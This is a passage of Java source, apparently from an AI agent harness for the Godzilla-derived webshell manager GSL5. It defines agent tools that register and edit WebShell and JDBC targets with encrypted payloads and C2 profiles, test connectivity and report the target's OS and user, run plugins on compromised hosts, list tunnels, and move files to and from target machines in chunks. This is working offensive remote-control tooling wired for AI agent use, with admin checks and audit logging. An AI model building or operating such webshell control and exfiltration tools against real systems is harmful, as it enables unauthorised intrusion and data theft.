                    return ToolResult.error("未找到插件: " + pluginId, System.currentTimeMillis() - t0);
                }
                Map<String, Object> params = new LinkedHashMap<String, Object>();
                if (args != null && args.has("params") && args.get("params").isJsonObject()) {
                    for (Map.Entry<String, JsonElement> e : args.getAsJsonObject("params").entrySet()) {
                        if (e.getValue() != null && !e.getValue().isJsonNull()) {
                            params.put(e.getKey(), e.getValue().isJsonPrimitive()
                                    ? e.getValue().getAsString()
                                    : WebJson.GSON.toJson(e.getValue()));
                        }
                    }
                }
                ShellSession session = sessionManager.getOrCreate(shellId);
                session.ensureInitialized();
                Map<String, Object> res = plugin.execute(session, params);
                AuditHelper.logForUser(ctx.username, session.getEntity(), "[AI-Harness] plugin_exec:" + pluginId, WebJson.GSON.toJson(params));
                String json = WebJson.GSON.toJson(res);
                outputSink.emit(json);
                return ToolResult.ok("插件 " + pluginId + " 执行完成", json, System.currentTimeMillis() - t0);
            }
        };
    }

    // ---- 12. tunnel_list ----

    private HarnessTool buildTunnelListTool() {
        return new BaseNativeTool(
                "tunnel_list",
                "列出 GSL5 当前运行中的 SOCKS5 / 端口转发 / HTTP 隧道状态。",
                "read",
                schema(null, "shellId", "string", "可选，仅过滤某个 Shell 下的隧道")
        ) {
            @Override
            public ToolResult execute(JsonObject args, RunContext ctx, RunCancellation signal, OutputSink outputSink) {
                long t0 = System.currentTimeMillis();
                String filter = argStr(args, "shellId", "");
                List<Map<String, Object>> list = tunnelManager.listTunnels(filter);
                String json = WebJson.GSON.toJson(list);
                outputSink.emit(json);
                return ToolResult.ok("活跃隧道 " + list.size() + " 条", json, System.currentTimeMillis() - t0);
            }
        };
    }


    // ---- Shell 添加 / 编辑 / 连通测试 ----

    private static boolean hasArg(JsonObject args, String key) {
        return args != null && args.has(key) && !args.get(key).isJsonNull();
    }

    private static String argTrim(JsonObject args, String key, String def) {
        String v = argStr(args, key, def);
        return v == null ? def : v.trim();
    }

    private static long elapsedSince(long t0) {
        return Math.max(0L, System.currentTimeMillis() - t0);
    }

    private HarnessTool buildShellAddTool() {
        return new BaseNativeTool(
                "shell_add",
                "新增一个 Shell 目标配置（支持 HTTP/HTTPS WebShell 与管理员直连 JDBC），保存后可立即进行连通测试。",
                "write",
                schema(new String[]{"url"},
                        "url", "string", "目标 URL：http(s)://... 或管理员直连 JDBC URL（jdbc:mysql://... 等）",
                        "password", "string", "连接密码（可选）",
                        "secretKey", "string", "连接密钥（可选）",
                        "payload", "string", "载荷名（默认 JavaDynamicPayload；直连 JDBC 默认 DirectJdbcPayload）",
                        "cryption", "string", "加密器（默认 JAVA_AES_BASE64；直连 JDBC 默认 DIRECT_JDBC）",
                        "encoding", "string", "编码（默认 Auto）",
                        "headers", "string", "请求头，每行 Key: Value（可选）",
                        "reqLeft", "string", "请求前缀（可选）",
                        "reqRight", "string", "请求后缀（可选）",
                        "connTimeout", "integer", "连接超时 ms（默认 10000）",
                        "readTimeout", "integer", "读取超时 ms（默认 60000）",
                        "proxyType", "string", "代理类型（默认 NO_PROXY）",
                        "proxyHost", "string", "代理主机（可选）",
                        "proxyPort", "integer", "代理端口（可选）",
                        "remark", "string", "备注（可选）",
                        "groupId", "string", "所属分组，默认 /",
                        "shellId", "string", "自定义 Shell ID（可选，默认自动生成 UUID）",
                        "c2Profile", "string", "C2 Profile 名称（可选）")
        ) {
            @Override
            public ToolResult execute(JsonObject args, RunContext ctx, RunCancellation signal, OutputSink outputSink) throws Exception {
                signal.throwIfAborted();
                long t0 = System.currentTimeMillis();
                String url = argTrim(args, "url", "");
                if (url.isEmpty()) return ToolResult.error("url 不能为空", elapsedSince(t0));
                boolean jdbc = DirectJdbcHelper.looksLikeJdbcUrl(url);
                if (jdbc) {
                    if (!ctx.isAdmin) return ToolResult.error("仅管理员可新增直连 JDBC Shell", elapsedSince(t0));
                    try { DirectJdbcHelper.validateJdbcUrl(url); }
                    catch (Exception e) { return ToolResult.error("JDBC URL 校验失败: " + e.getMessage(), elapsedSince(t0)); }
                }
                ShellEntity sh = new ShellEntity();
                String rawId = argStr(args, "shellId", "");
                if (rawId != null && !rawId.isEmpty()) {
                    if (!rawId.equals(rawId.trim())) return ToolResult.error("shellId 不能包含首尾空白", elapsedSince(t0));
                    sh.setId(rawId);
                }
                sh.setUrl(url);
                sh.setPassword(argStr(args, "password", ""));
                sh.setSecretKey(argStr(args, "secretKey", ""));
                String defaultPayload = jdbc ? "DirectJdbcPayload" : "JavaDynamicPayload";
                String defaultCryption = jdbc ? "DIRECT_JDBC" : "JAVA_AES_BASE64";
                String payload = argTrim(args, "payload", defaultPayload);
                if (payload.isEmpty()) payload = defaultPayload;
                String cryption = argTrim(args, "cryption", defaultCryption);
                if (cryption.isEmpty()) cryption = defaultCryption;
                sh.setPayload(payload);
                sh.setCryption(cryption);
                String encoding = argTrim(args, "encoding", "Auto");
                sh.setEncoding(encoding.isEmpty() ? "Auto" : encoding);
                String headers = argStr(args, "headers", "");
                if (headers != null && !headers.trim().isEmpty()) sh.setHeader(headers);
                else sh.setHeader("");
                sh.setReqLeft(argStr(args, "reqLeft", ""));
                sh.setReqRight(argStr(args, "reqRight", ""));
                int connTimeout = argInt(args, "connTimeout", 10000);
                if (connTimeout <= 0) connTimeout = 10000;
                int readTimeout = argInt(args, "readTimeout", 60000);
                if (readTimeout <= 0) readTimeout = 60000;
                sh.setConnTimeout(connTimeout);
                sh.setReadTimeout(readTimeout);
                String proxyType = argTrim(args, "proxyType", "NO_PROXY");
                sh.setProxyType(proxyType.isEmpty() ? "NO_PROXY" : proxyType);
                sh.setProxyHost(argStr(args, "proxyHost", ""));
                sh.setProxyPort(Math.max(0, argInt(args, "proxyPort", 0)));
                sh.setRemark(argStr(args, "remark", ""));
                if (jdbc && !DirectJdbcHelper.isDirectJdbc(sh)) {
                    return ToolResult.error("直连 JDBC Shell 需使用 DirectJdbcPayload / DIRECT_JDBC 组合", elapsedSince(t0));
                }
                int affected = Db.addShell(sh);
                if (affected <= 0) return ToolResult.error("新增 Shell 失败（ID 可能已存在或数据库错误）", elapsedSince(t0));
                String group = argTrim(args, "groupId", "/");
                if (group.isEmpty()) group = "/";
                try { sh.setGroup(group); } catch (Throwable ignored) {}
                if (!"/".equals(group)) { try { Db.addGroup(group); } catch (Throwable ignored) {} }
                String c2 = argTrim(args, "c2Profile", "");
                if (!c2.isEmpty()) { try { sh.setC2ProfileName2(c2); } catch (Throwable ignored) {} }
                AuditHelper.logForUser(ctx.username, sh, "[AI-Harness] shell_add", url + " id=" + sh.getId());
                Map<String, Object> out = new LinkedHashMap<String, Object>();
                out.put("id", sh.getId());
                out.put("url", url);
                out.put("payload", sh.getPayload());
                out.put("cryption", sh.getCryption());
                out.put("encoding", sh.getEncoding());
                out.put("remark", sh.getRemark());
                out.put("groupId", group);
                String json = WebJson.GSON.toJson(out);
                outputSink.emit(json);
                return ToolResult.ok("已新增 Shell " + sh.getId(), json, elapsedSince(t0));
            }
        };
    }

    private HarnessTool buildShellEditTool() {
        return new BaseNativeTool(
                "shell_edit",
                "编辑已存在的 Shell 目标配置（仅更新传入的字段；支持修改分组、备注、超时、代理、C2 Profile 与 note）。",
                "write",
                schema(new String[]{"shellId"},
                        "shellId", "string", "要编辑的 Shell ID",
                        "url", "string", "新 URL（可选）",
                        "password", "string", "新密码（可选）",
                        "secretKey", "string", "新密钥（可选）",
                        "payload", "string", "新载荷名（可选）",
                        "cryption", "string", "新加密器（可选）",
                        "encoding", "string", "新编码（可选）",
                        "headers", "string", "新请求头（每行 Key: Value，可选）",
                        "reqLeft", "string", "新请求前缀（可选）",
                        "reqRight", "string", "新请求后缀（可选）",
                        "connTimeout", "integer", "新连接超时 ms（可选）",
                        "readTimeout", "integer", "新读取超时 ms（可选）",
                        "proxyType", "string", "新代理类型（可选）",
                        "proxyHost", "string", "新代理主机（可选）",
                        "proxyPort", "integer", "新代理端口（可选）",
                        "remark", "string", "新备注（可选）",
                        "groupId", "string", "新所属分组（可选）",
                        "c2Profile", "string", "新 C2 Profile 名称（可选）",
                        "note", "string", "新笔记（可选）")
        ) {
            @Override
            public ToolResult execute(JsonObject args, RunContext ctx, RunCancellation signal, OutputSink outputSink) throws Exception {
                signal.throwIfAborted();
                long t0 = System.currentTimeMillis();
                String rawId = argStr(args, "shellId", "");
                if (rawId == null || rawId.isEmpty()) return ToolResult.error("shellId 不能为空", elapsedSince(t0));
                if (!rawId.equals(rawId.trim())) return ToolResult.error("Invalid shellId", elapsedSince(t0));
                ShellEntity sh = Db.getOneShell(rawId);
                if (sh == null) return ToolResult.error("Shell 不存在: " + rawId, elapsedSince(t0));
                boolean wasDirect = DirectJdbcHelper.isDirectJdbc(sh) || DirectJdbcHelper.looksLikeJdbcUrl(sh.getUrl());
                if (wasDirect && !ctx.isAdmin) return ToolResult.error("仅管理员可编辑直连 JDBC Shell", elapsedSince(t0));

                if (hasArg(args, "url")) {
                    String v = argTrim(args, "url", "");
                    if (v.isEmpty()) return ToolResult.error("url 不能为空", elapsedSince(t0));
                    if (DirectJdbcHelper.looksLikeJdbcUrl(v)) {
                        if (!ctx.isAdmin) return ToolResult.error("仅管理员可使用直连 JDBC URL", elapsedSince(t0));
                        try { DirectJdbcHelper.validateJdbcUrl(v); }
                        catch (Exception e) { return ToolResult.error("JDBC URL 校验失败: " + e.getMessage(), elapsedSince(t0)); }
                    }
                    sh.setUrl(v);
                }
                if (hasArg(args, "password")) sh.setPassword(argStr(args, "password", ""));
                if (hasArg(args, "secretKey")) sh.setSecretKey(argStr(args, "secretKey", ""));
                if (hasArg(args, "payload")) sh.setPayload(argTrim(args, "payload", sh.getPayload()));
                if (hasArg(args, "cryption")) sh.setCryption(argTrim(args, "cryption", sh.getCryption()));
                if (hasArg(args, "encoding")) sh.setEncoding(argTrim(args, "encoding", "Auto"));
                if (hasArg(args, "headers")) {
                    String h = argStr(args, "headers", "");
                    if (h == null || h.trim().isEmpty()) sh.setHeader(""); else sh.setHeader(h);
                }
                if (hasArg(args, "reqLeft")) sh.setReqLeft(argStr(args, "reqLeft", ""));
                if (hasArg(args, "reqRight")) sh.setReqRight(argStr(args, "reqRight", ""));
                if (hasArg(args, "connTimeout")) {
                    int v = argInt(args, "connTimeout", sh.getConnTimeout());
                    sh.setConnTimeout(v > 0 ? v : 10000);
                }
                if (hasArg(args, "readTimeout")) {
                    int v = argInt(args, "readTimeout", sh.getReadTimeout());
                    sh.setReadTimeout(v > 0 ? v : 60000);
                }
                if (hasArg(args, "proxyType")) sh.setProxyType(argTrim(args, "proxyType", "NO_PROXY"));
                if (hasArg(args, "proxyHost")) sh.setProxyHost(argStr(args, "proxyHost", ""));
                if (hasArg(args, "proxyPort")) sh.setProxyPort(Math.max(0, argInt(args, "proxyPort", 0)));
                if (hasArg(args, "remark")) sh.setRemark(argStr(args, "remark", ""));
                if (DirectJdbcHelper.looksLikeJdbcUrl(sh.getUrl())) {
                    if (!ctx.isAdmin) return ToolResult.error("仅管理员可使用直连 JDBC Shell", elapsedSince(t0));
                    if (!DirectJdbcHelper.isDirectJdbc(sh)) {
                        return ToolResult.error("直连 JDBC Shell 需使用 DirectJdbcPayload / DIRECT_JDBC 组合", elapsedSince(t0));
                    }
                    try { DirectJdbcHelper.validateJdbcUrl(sh.getUrl()); }
                    catch (Exception e) { return ToolResult.error("JDBC URL 校验失败: " + e.getMessage(), elapsedSince(t0)); }
                }
                int affected = Db.updateShell(sh);
                if (affected <= 0) return ToolResult.error("编辑 Shell 失败（数据库未更新）", elapsedSince(t0));
                String group = null;
                if (hasArg(args, "groupId")) {
                    group = argTrim(args, "groupId", "/");
                    if (group.isEmpty()) group = "/";
                    try { sh.setGroup(group); } catch (Throwable ignored) {}
                    if (!"/".equals(group)) { try { Db.addGroup(group); } catch (Throwable ignored) {} }
                }
                if (hasArg(args, "c2Profile")) {
                    try { sh.setC2ProfileName2(argTrim(args, "c2Profile", "")); } catch (Throwable ignored) {}
                }
                if (hasArg(args, "note")) {
                    try { Db.updateShellNote(rawId, argStr(args, "note", "")); } catch (Throwable ignored) {}
                }
                try { sessionManager.invalidate(rawId); } catch (Throwable ignored) {}
                try { shells.plugins.generic.McpService.invalidateShellCache(rawId); } catch (Throwable ignored) {}
                AuditHelper.logForUser(ctx.username, sh, "[AI-Harness] shell_edit", sh.getUrl() + " id=" + rawId);
                Map<String, Object> out = new LinkedHashMap<String, Object>();
                out.put("id", rawId);
                out.put("url", sh.getUrl());
                out.put("payload", sh.getPayload());
                out.put("cryption", sh.getCryption());
                out.put("encoding", sh.getEncoding());
                out.put("remark", sh.getRemark());
                if (group == null) {
                    Map<String, String> groups = Db.getAllShellGroups();
                    group = groups.getOrDefault(rawId, "/");
                }
                out.put("groupId", group);
                String json = WebJson.GSON.toJson(out);
                outputSink.emit(json);
                return ToolResult.ok("已更新 Shell " + rawId, json, elapsedSince(t0));
            }
        };
    }

    private HarnessTool buildShellTestTool() {
        return new BaseNativeTool(
                "shell_test",
                "对已保存的 Shell 执行连通测试并初始化会话，返回目标 OS/当前用户/当前目录等基础信息。",
                "exec",
                schema(null,
                        "shellId", "string", "可选，要测试的 Shell ID；默认使用当前绑定 Shell")
        ) {
            @Override
            public ToolResult execute(JsonObject args, RunContext ctx, RunCancellation signal, OutputSink outputSink) throws Exception {
                signal.throwIfAborted();
                long t0 = System.currentTimeMillis();
                String shellId = resolveShellId(args, ctx);
                ShellEntity raw = Db.getOneShell(shellId);
                if (raw == null) return ToolResult.error("Shell 不存在: " + shellId, elapsedSince(t0));
                if (DirectJdbcHelper.isDirectJdbc(raw) && !ctx.isAdmin) {
                    return ToolResult.error("仅管理员可测试直连 JDBC Shell", elapsedSince(t0));
                }
                Map<String, Object> info;
                try {
                    info = sessionManager.testAndInit(shellId);
                } catch (Throwable t) {
                    String msg = t.getMessage() != null ? t.getMessage() : t.getClass().getSimpleName();
                    return ToolResult.error("连通测试失败: " + msg, elapsedSince(t0));
                }
                AuditHelper.logForUser(ctx.username, raw, "[AI-Harness] shell_test", "connected=true");
                Map<String, Object> out = new LinkedHashMap<String, Object>();
                out.put("shellId", shellId);
                out.put("connected", true);
                out.put("info", info);
                String json = WebJson.GSON.toJson(out);
                outputSink.emit(json);
                String summary = "连通成功: " + String.valueOf(info.getOrDefault("osInfo", "")) + " | "
                        + String.valueOf(info.getOrDefault("currentUser", ""));
                return ToolResult.ok(summary, json, elapsedSince(t0));
            }
        };
    }

    // ---- 大文件下载 / 上传 ----

    private HarnessTool buildFileDownloadTool() {
        return new BaseNativeTool(
                "file_download",
                "从目标机器下载文件到 GSL5 本地目录（tmp/output/GodzillaCache），大文件自动分块写入并回报大小与进度信息。",
                "write",
                schema(new String[]{"remotePath"},
                        "remotePath", "string", "目标远程文件路径",
                        "localPath", "string", "本地保存路径（必须位于 GSL5 的 tmp/output/GodzillaCache 下，可选；默认 output/<文件名>）",
                        "chunkSize", "integer", "分块大小 bytes（可选，默认使用 Shell 设置，约 1MB）",
                        "shellId", "string", "可选，默认使用当前绑定 Shell")
        ) {
            @Override
            public ToolResult execute(JsonObject args, RunContext ctx, RunCancellation signal, OutputSink outputSink) throws Exception {
                signal.throwIfAborted();
                long t0 = System.currentTimeMillis();
                String remoteReq = argTrim(args, "remotePath", argTrim(args, "path", ""));
                if (remoteReq.isEmpty()) return ToolResult.error("remotePath 不能为空", elapsedSince(t0));
                String shellId = resolveShellId(args, ctx);
                ShellEntity sh = sessionManager.requirePayloadInitialized(shellId);
                Payload pl = sh.getPayloadModule();
                boolean isWin = false;
                try { isWin = pl.isWindows(); } catch (Throwable ignored) {}
                String remotePath = normalizeRemotePath(remoteReq, isWin);
                String fileName = extractRemoteFilename(remotePath);
                Path localPath;
                try {
                    localPath = resolveHarnessLocalPath(argStr(args, "localPath", ""), fileName, true);
                } catch (Exception e) {
                    return ToolResult.error(e.getMessage(), elapsedSince(t0));
                }
                int chunkSize = resolveHarnessChunkSize(argInt(args, "chunkSize", 0),
                        sh.getOnceBigFileDownloadByteNum(), 1048576, 64 * 1024, 16 * 1024 * 1024);
                long size = -1L;
                try { size = pl.getFileSize(remotePath); } catch (Throwable ignored) {}
                long total = 0L;
                int chunks = 0;
                try {
                    if (size > chunkSize) {
                        try (RandomAccessFile raf = new RandomAccessFile(localPath.toFile(), "rw")) {
                            raf.setLength(size);
                            long pos = 0L;
                            while (pos < size) {
                                signal.throwIfAborted();
                                int want = (int) Math.min((long) chunkSize, size - pos);
                                byte[] part = pl.bigFileDownload(remotePath, pos, want);
                                if (part == null || part.length == 0) {
                                    throw new IllegalStateException("分块下载返回空数据 at offset=" + pos);
                                }
                                raf.seek(pos);
                                raf.write(part);
                                pos += part.length;
                                total += part.length;
                                chunks++;
                            }
                        }
                    } else {
                        byte[] data = pl.downloadFile(remotePath);
                        if (data == null) return ToolResult.error("下载失败或文件不存在: " + remotePath, elapsedSince(t0));
                        Files.write(localPath, data);
                        total = data.length;
                        chunks = 1;
                    }
                } catch (InterruptedException ie) {
                    throw ie;
                } catch (Throwable t) {
                    String msg = t.getMessage() != null ? t.getMessage() : t.getClass().getSimpleName();
                    AuditHelper.logForUser(ctx.username, sh, "[AI-Harness] file_download-FAILED", remotePath + " -> " + localPath + ": " + msg);
                    return ToolResult.error("下载失败: " + msg, elapsedSince(t0));
                }
                AuditHelper.logForUser(ctx.username, sh, "[AI-Harness] file_download",
                        remotePath + " -> " + localPath + " (" + total + " bytes)");
                Map<String, Object> out = new LinkedHashMap<String, Object>();
                out.put("remotePath", remotePath);
                out.put("localPath", localPath.toString());
                out.put("size", total);
                out.put("chunks", chunks);
                out.put("chunkSize", chunkSize);
                out.put("largeFile", size > chunkSize);
                String json = WebJson.GSON.toJson(out);
                outputSink.emit(json);
                return ToolResult.ok("已下载到 " + localPath + " (" + total + " bytes)", json, elapsedSince(t0));
            }
        };
    }

    private HarnessTool buildFileUploadTool() {
        return new BaseNativeTool(
                "file_upload",
                "上传本地文件或 Base64 内容到目标机器（大文件自动分块上传）；本地文件仅允许从 GSL5 tmp/output/GodzillaCache 目录读取。",
                "write",
                schema(new String[]{"remotePath"},
                        "remotePath", "string", "目标远程文件路径（若以 / 或 \\ 结尾则自动拼接文件名）",
                        "localPath", "string", "GSL5 本机文件路径（必须位于 tmp/output/GodzillaCache 下；大文件推荐）",
                        "contentBase64", "string", "文件内容 Base64（可选，适合小/中文件）",
                        "content", "string", "文件文本内容 UTF-8（可选，适合小文本）",
                        "chunkSize", "integer", "分块大小 bytes（可选，默认使用 Shell 设置）",
                        "shellId", "string", "可选，默认使用当前绑定 Shell")
        ) {
            @Override
            public ToolResult execute(JsonObject args, RunContext ctx, RunCancellation signal, OutputSink outputSink) throws Exception {
                signal.throwIfAborted();
                long t0 = System.currentTimeMillis();
                String remoteReq = argTrim(args, "remotePath", "");
                if (remoteReq.isEmpty()) return ToolResult.error("remotePath 不能为空", elapsedSince(t0));
                String shellId = resolveShellId(args, ctx);
                ShellEntity sh = sessionManager.requirePayloadInitialized(shellId);
                Payload pl = sh.getPayloadModule();
                boolean isWin = false;
                try { isWin = pl.isWindows(); } catch (Throwable ignored) {}
                String remotePath = normalizeRemotePath(remoteReq, isWin);
                int chunkSize = resolveHarnessChunkSize(argInt(args, "chunkSize", 0),
                        sh.getOnceBigFileUploadByteNum(), 512 * 1024, 64 * 1024, 16 * 1024 * 1024);

                String localArg = argTrim(args, "localPath", "");
                String b64Arg = argTrim(args, "contentBase64", argTrim(args, "base64", ""));
                boolean hasContent = hasArg(args, "content");
                long size = 0L;
                long total = 0L;
                int chunks = 0;
                String sourceDesc;
                try {
                    if (!localArg.isEmpty()) {
                        Path localPath = resolveHarnessLocalPath(localArg, "", false);
                        if (!Files.isRegularFile(localPath)) return ToolResult.error("本地文件不存在: " + localPath, elapsedSince(t0));
                        if (isTrailingSeparator(remotePath)) remotePath = appendPath(remotePath, localPath.getFileName().toString());
                        size = Files.size(localPath);
                        if (size > 2L * 1024L * 1024L * 1024L) return ToolResult.error("文件超过 2GB 上限", elapsedSince(t0));
                        if (size <= chunkSize) {
                            byte[] data = Files.readAllBytes(localPath);
                            boolean ok = pl.uploadFile(remotePath, data);
                            if (!ok) return ToolResult.error("上传失败: uploadFile returned false", elapsedSince(t0));
                            total = data.length;
                            chunks = 1;
                        } else {
                            byte[] buf = new byte[chunkSize];
                            try (FileInputStream in = new FileInputStream(localPath.toFile())) {
                                long pos = 0L;
                                int n;
                                while ((n = in.read(buf)) != -1) {
                                    signal.throwIfAborted();
                                    byte[] chunk = (n == buf.length) ? buf : java.util.Arrays.copyOf(buf, n);
                                    pl.bigFileUpload(remotePath, pos, chunk);
                                    pos += n;
                                    total += n;
                                    chunks++;
                                }
                            }
                        }
                        sourceDesc = localPath.toString();
                    } else if (!b64Arg.isEmpty()) {
                        byte[] data;
                        try { data = Base64.getDecoder().decode(b64Arg); }
                        catch (Exception e) { return ToolResult.error("contentBase64 解码失败", elapsedSince(t0)); }
                        if (data.length > 32 * 1024 * 1024) return ToolResult.error("Base64 内容超过 32MB，请改用 localPath 分块上传", elapsedSince(t0));
                        if (isTrailingSeparator(remotePath)) remotePath = appendPath(remotePath, "upload.bin");
                        size = data.length;
                        if (size <= chunkSize) {
                            boolean ok = pl.uploadFile(remotePath, data);
                            if (!ok) return ToolResult.error("上传失败: uploadFile returned false", elapsedSince(t0));
                            total = data.length;
                            chunks = 1;
                        } else {
                            long pos = 0L;
                            while (pos < size) {
                                signal.throwIfAborted();
                                int n = (int) Math.min((long) chunkSize, size - pos);
                                byte[] chunk = java.util.Arrays.copyOfRange(data, (int) pos, (int) pos + n);
                                pl.bigFileUpload(remotePath, pos, chunk);
                                pos += n;
                                total += n;
                                chunks++;
                            }
                        }
                        sourceDesc = "base64(" + size + " bytes)";
                    } else if (hasContent) {
                        byte[] data = argStr(args, "content", "").getBytes(StandardCharsets.UTF_8);
                        if (isTrailingSeparator(remotePath)) remotePath = appendPath(remotePath, "upload.txt");
                        size = data.length;
                        if (size <= chunkSize) {
                            boolean ok = pl.uploadFile(remotePath, data);
                            if (!ok) return ToolResult.error("上传失败: uploadFile returned false", elapsedSince(t0));
                            total = data.length;
                            chunks = 1;
                        } else {
                            long pos = 0L;
                            while (pos < size) {
                                signal.throwIfAborted();
                                int n = (int) Math.min((long) chunkSize, size - pos);
                                byte[] chunk = java.util.Arrays.copyOfRange(data, (int) pos, (int) pos + n);
                                pl.bigFileUpload(remotePath, pos, chunk);
                                pos += n;
                                total += n;
                                chunks++;
                            }
                        }
                        sourceDesc = "content(" + size + " bytes)";
                    } else {
                        return ToolResult.error("需提供 localPath、contentBase64 或 content 之一", elapsedSince(t0));
                    }
                } catch (InterruptedException ie) {
                    throw ie;
                } catch (IllegalArgumentException e) {
                    return ToolResult.error(e.getMessage(), elapsedSince(t0));
                } catch (Throwable t) {
                    String msg = t.getMessage() != null ? t.getMessage() : t.getClass().getSimpleName();
                    AuditHelper.logForUser(ctx.username, sh, "[AI-Harness] file_upload-FAILED", remotePath + ": " + msg);
                    return ToolResult.error("上传失败: " + msg, elapsedSince(t0));
                }
                long remoteSize = -1L;
                try { remoteSize = pl.getFileSize(remotePath); } catch (Throwable ignored) {}
                AuditHelper.logForUser(ctx.username, sh, "[AI-Harness] file_upload",
                        sourceDesc + " -> " + remotePath + " (" + total + " bytes" + (remoteSize > 0 ? ", remote=" + remoteSize : "") + ")");
                Map<String, Object> out = new LinkedHashMap<String, Object>();
                out.put("remotePath", remotePath);
                out.put("source", sourceDesc);
                out.put("size", total);
                out.put("chunks", chunks);
                out.put("chunkSize", chunkSize);
                out.put("largeFile", size > chunkSize);
                if (remoteSize > 0) out.put("remoteSize", remoteSize);
                String json = WebJson.GSON.toJson(out);
                outputSink.emit(json);
                String note = (remoteSize > 0 && remoteSize != total) ? ("（注意：远端大小 " + remoteSize + " 与上传大小不一致）") : "";
                return ToolResult.ok("已上传到 " + remotePath + " (" + total + " bytes)" + note, json, elapsedSince(t0));
            }
        };
    }

    private static int resolveHarnessChunkSize(int requested, int shellDefault, int fallback, int min, int max) {
        int v = requested > 0 ? requested : (shellDefault > 0 ? shellDefault : fallback);
        return Math.max(min, Math.min(max, v));
    }

    private static String extractRemoteFilename(String path) {
        if (path == null) return "download.bin";
        String normalized = path.replace('\\', '/');
        int idx = normalized.lastIndexOf('/');
        String name = idx >= 0 ? normalized.substring(idx + 1) : normalized;
        if (name.trim().isEmpty()) name = "download.bin";
        name = name.replaceAll("[\\\\/:*?\"<>|\\r\\n]", "_").trim();
        if (name.isEmpty() || ".".equals(name) || "..".equals(name)) name = "download.bin";
        return name;
    }

    private static boolean isTrailingSeparator(String path) {
        return path != null && (path.endsWith("/") || path.endsWith("\\"));
    }

    private static String appendPath(String dir, String name) {
        if (dir.endsWith("/") || dir.endsWith("\\")) return dir + name;
        String sep = dir.matches("^[A-Za-z]:\\\\.*") ? "\\" : "/";
        return dir + sep + name;
    }

    private static Path resolveHarnessLocalPath(String raw, String fallbackName, boolean forWrite) {
        Path root = Paths.get(System.getProperty("user.dir", ".")).toAbsolutePath().normalize();
        Path candidate;
        if (raw == null || raw.trim().isEmpty()) {
            if (fallbackName == null || fallbackName.trim().isEmpty()) {
                throw new IllegalArgumentException("localPath 不能为空");
            }
            candidate = root.resolve("output").resolve(fallbackName).normalize();
        } else {
            try {
                Path p = Paths.get(raw.trim());
                candidate = (p.isAbsolute() ? p : root.resolve(p)).toAbsolutePath().normalize();
            } catch (Exception e) {
                throw new IllegalArgumentException("本地路径无效: " + e.getMessage());
            }
        }
        if (candidate.getFileName() == null) throw new IllegalArgumentException("本地路径无效: " + candidate);
        Path check = candidate;
        try {
            if (Files.exists(candidate)) {
                check = candidate.toRealPath();
            } else {
                Path parent = candidate.getParent();
                if (parent != null && Files.exists(parent)) {
                    check = parent.toRealPath().resolve(candidate.getFileName()).normalize();
                }
            }
        } catch (Throwable ignored) {}
        Path[] allowed = new Path[]{
                root.resolve("tmp").normalize(),
                root.resolve("output").normalize(),
                root.resolve("GodzillaCache").normalize()
        };
        boolean ok = false;
        for (Path a : allowed) {
            Path ar = a;
            try { if (Files.exists(a)) ar = a.toRealPath(); } catch (Throwable ignored) {}
            if (check.startsWith(ar)) { ok = true; break; }
        }
        if (!ok) {
            throw new IllegalArgumentException("本地路径必须位于 GSL5 的 tmp/output/GodzillaCache 目录下: " + candidate);
        }
        if (Files.isDirectory(candidate)) throw new IllegalArgumentException("本地路径不能是目录: " + candidate);
        if (forWrite) {
            try {
                Path parent = candidate.getParent();
                if (parent != null) Files.createDirectories(parent);
            } catch (Exception e) {
                throw new IllegalArgumentException("无法创建本地目录: " + e.getMessage());
            }
        } else if (!Files.isRegularFile(candidate)) {
            throw new IllegalArgumentException("本地文件不存在: " + candidate);
        }
        return candidate;
    }

    // ---- Shared low-level helpers ----

    private static String normalizeRemotePath(String raw, boolean isWin) {
        if (raw == null) return "";
        String p = raw.trim();
        if (p.isEmpty()) return "";
        if (isWin) {
            p = p.replace('/', '\\');
            if (p.length() == 2 && p.charAt(1) == ':') p = p + "\\";
            return p;
        }
        p = p.replace('\\', '/');
        while (p.contains("//")) p = p.replace("//", "/");
        return p;
    }

    private static List<List<String>> parseProcNet(Payload pl, String proto, String path, boolean udp) {
        List<List<String>> out = new ArrayList<List<String>>();
        try {
            byte[] data = pl.downloadFile(path);
            if (data == null || data.length == 0) return out;
            String text = new String(data, StandardCharsets.UTF_8);
            String[] lines = text.split("\n");
            for (int i = 1; i < lines.length; i++) {
                String line = lines[i].trim();
                if (line.isEmpty()) continue;
                String[] cols = line.split("\\s+");
                if (cols.length < 4) continue;
                String local = decodeProcHexAddr(cols[1]);
                String remote = decodeProcHexAddr(cols[2]);
                String stCode = cols[3].toUpperCase(Locale.ROOT);
                String status = LINUX_TCP_STATES.getOrDefault(stCode, udp ? "NONE" : stCode);
                out.add(Arrays.asList(proto, local, remote, status));
            }
        } catch (Throwable ignored) {
        }
        return out;
    }

    private static String decodeProcHexAddr(String hexAddr) {
        int colon = hexAddr.indexOf(':');
        if (colon <= 0) return hexAddr;
        String ipHex = hexAddr.substring(0, colon);
        String portHex = hexAddr.substring(colon + 1);
        try {
            int port = Integer.parseInt(portHex, 16);
            if (ipHex.length() == 8) {
                int b3 = Integer.parseInt(ipHex.substring(0, 2), 16);
                int b2 = Integer.parseInt(ipHex.substring(2, 4), 16);
                int b1 = Integer.parseInt(ipHex.substring(4, 6), 16);
                int b0 = Integer.parseInt(ipHex.substring(6, 8), 16);
                return b0 + "." + b1 + "." + b2 + "." + b3 + ":" + port;
            }
            return ipHex + ":" + port;
        } catch (Exception e) {
            return hexAddr;
        }
    }
}
